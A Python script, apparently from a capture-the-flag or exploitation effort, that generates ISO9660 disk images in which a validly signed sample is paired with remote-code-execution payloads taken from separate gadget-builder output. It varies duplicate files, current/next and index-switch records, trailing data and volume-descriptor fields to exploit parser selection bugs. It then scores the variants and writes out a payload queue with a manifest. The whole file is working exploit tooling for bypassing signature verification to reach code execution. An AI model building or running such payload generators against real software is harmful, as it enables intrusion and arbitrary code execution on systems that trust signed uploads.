#!/usr/bin/env python3
"""Build a compact queue for ISO9660 volume/file parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-iso9660-payloads"
SECTOR = 2048


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def both32(n: int) -> bytes:
    return struct.pack("<I", n) + struct.pack(">I", n)


def both16(n: int) -> bytes:
    return struct.pack("<H", n) + struct.pack(">H", n)


def pad_sector(data: bytes) -> bytes:
    return data + b"\x00" * ((SECTOR - len(data) % SECTOR) % SECTOR)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown ISO value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def dir_record(extent: int, size: int, flags: int, file_id: bytes) -> bytes:
    body = bytearray()
    body.append(0)  # filled after padding
    body.append(0)
    body.extend(both32(extent))
    body.extend(both32(size))
    body.extend(b"\x7e\x01\x01\x00\x00\x00\x00")
    body.append(flags)
    body.append(0)
    body.append(0)
    body.extend(both16(1))
    body.append(len(file_id))
    body.extend(file_id)
    if len(body) % 2:
        body.append(0)
    body[0] = len(body)
    return bytes(body)


def path_table_le(root_extent: int) -> bytes:
    rec = bytes([1, 0]) + struct.pack("<I", root_extent) + struct.pack("<H", 1) + b"\x00\x00"
    return rec.ljust(SECTOR, b"\x00")


def path_table_be(root_extent: int) -> bytes:
    rec = bytes([1, 0]) + struct.pack(">I", root_extent) + struct.pack(">H", 1) + b"\x00\x00"
    return rec.ljust(SECTOR, b"\x00")


def pvd(total_sectors: int, root_extent: int, root_size: int, app_use: bytes) -> bytes:
    data = bytearray(SECTOR)
    data[0] = 1
    data[1:6] = b"CD001"
    data[6] = 1
    data[8:40] = b"CUCUMBER FARM".ljust(32, b" ")
    data[40:72] = b"CODEX04".ljust(32, b" ")
    data[80:88] = both32(total_sectors)
    data[120:124] = both16(1)
    data[124:128] = both16(1)
    data[128:132] = both16(SECTOR)
    data[132:140] = both32(10)
    data[140:144] = struct.pack("<I", 18)
    data[148:152] = struct.pack(">I", 19)
    data[156 : 156 + 34] = dir_record(root_extent, root_size, 2, b"\x00")
    data[318:446] = b"CODEX04_SET".ljust(128, b" ")
    data[446:574] = b"CUCUMBER_PUBLISHER".ljust(128, b" ")
    data[574:702] = b"CUCUMBER_PREPARER".ljust(128, b" ")
    data[702:830] = b"CUCUMBER_APPLICATION".ljust(128, b" ")
    data[813:830] = b"CDX04.ISO;1".ljust(17, b" ")
    data[883 : 883 + min(512, len(app_use))] = app_use[:512]
    return bytes(data)


def terminator() -> bytes:
    data = bytearray(SECTOR)
    data[0] = 255
    data[1:6] = b"CD001"
    data[6] = 1
    return bytes(data)


def iso_image(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    root_extent = 20
    file_start = 21
    file_entries: list[tuple[bytes, int, bytes]] = []
    app_use = b""
    trailing = b""

    if container_kind == "files":
        for idx, group in enumerate(groups):
            file_entries.append((f"SAVE{idx}.TXT;1".encode("ascii"), file_start + idx, fields_text(group, value_mode)))
    elif container_kind == "duplicate_files":
        for idx, group in enumerate(groups):
            file_entries.append((b"SAVE.TXT;1", file_start + idx, fields_text(group, value_mode)))
    elif container_kind == "current_next_files":
        names = [b"CURRENT.TXT;1", b"NEXT.TXT;1", b"ACTIVE.TXT;1", b"INDEX.TXT;1"]
        for idx, group in enumerate(groups):
            file_entries.append((names[idx % len(names)], file_start + idx, fields_text(group, value_mode)))
    elif container_kind == "pvd_app_then_files":
        app_use = fields_text(groups[-1], value_mode) if groups else b""
        for idx, group in enumerate(groups[:1] or groups):
            file_entries.append((f"SAVE{idx}.TXT;1".encode("ascii"), file_start + idx, fields_text(group, value_mode)))
    elif container_kind == "files_then_trailing":
        first = groups[:1] or [[]]
        rest = groups[1:] or groups[:1]
        for idx, group in enumerate(first):
            file_entries.append((f"SAVE{idx}.TXT;1".encode("ascii"), file_start + idx, fields_text(group, value_mode)))
        trailing = b"\n".join(fields_text(group, value_mode) for group in rest)
    else:
        raise ValueError(f"unknown ISO container kind {container_kind}")

    root_records = [dir_record(root_extent, SECTOR, 2, b"\x00"), dir_record(root_extent, SECTOR, 2, b"\x01")]
    data_sectors: list[bytes] = []
    for file_id, extent, content in file_entries:
        root_records.append(dir_record(extent, len(content), 0, file_id))
        data_sectors.append(pad_sector(content))
    root_dir = b"".join(root_records).ljust(SECTOR, b"\x00")
    total_sectors = max(file_start + len(data_sectors), 21)
    sectors = [b"\x00" * SECTOR for _ in range(16)]
    sectors.append(pvd(total_sectors, root_extent, SECTOR, app_use))
    sectors.append(terminator())
    sectors.append(path_table_le(root_extent))
    sectors.append(path_table_be(root_extent))
    sectors.append(root_dir)
    sectors.extend(data_sectors)
    return b"".join(sectors) + trailing


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"files", "duplicate_files", "current_next_files"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1200
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, iso_image(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["files", "duplicate_files", "current_next_files", "pvd_app_then_files", "files_then_trailing"]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "iso_valid_then_rce_files", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "iso_rce_then_valid_files", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "iso_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "iso_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "iso_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "iso_full_inner_valid_then_rce_files", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "iso_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "iso_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "iso_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_iso9660_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_iso9660",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in ISO9660 volume/file records to target ISO parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_iso9660_rank"] = idx
        rec["inner_iso9660_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
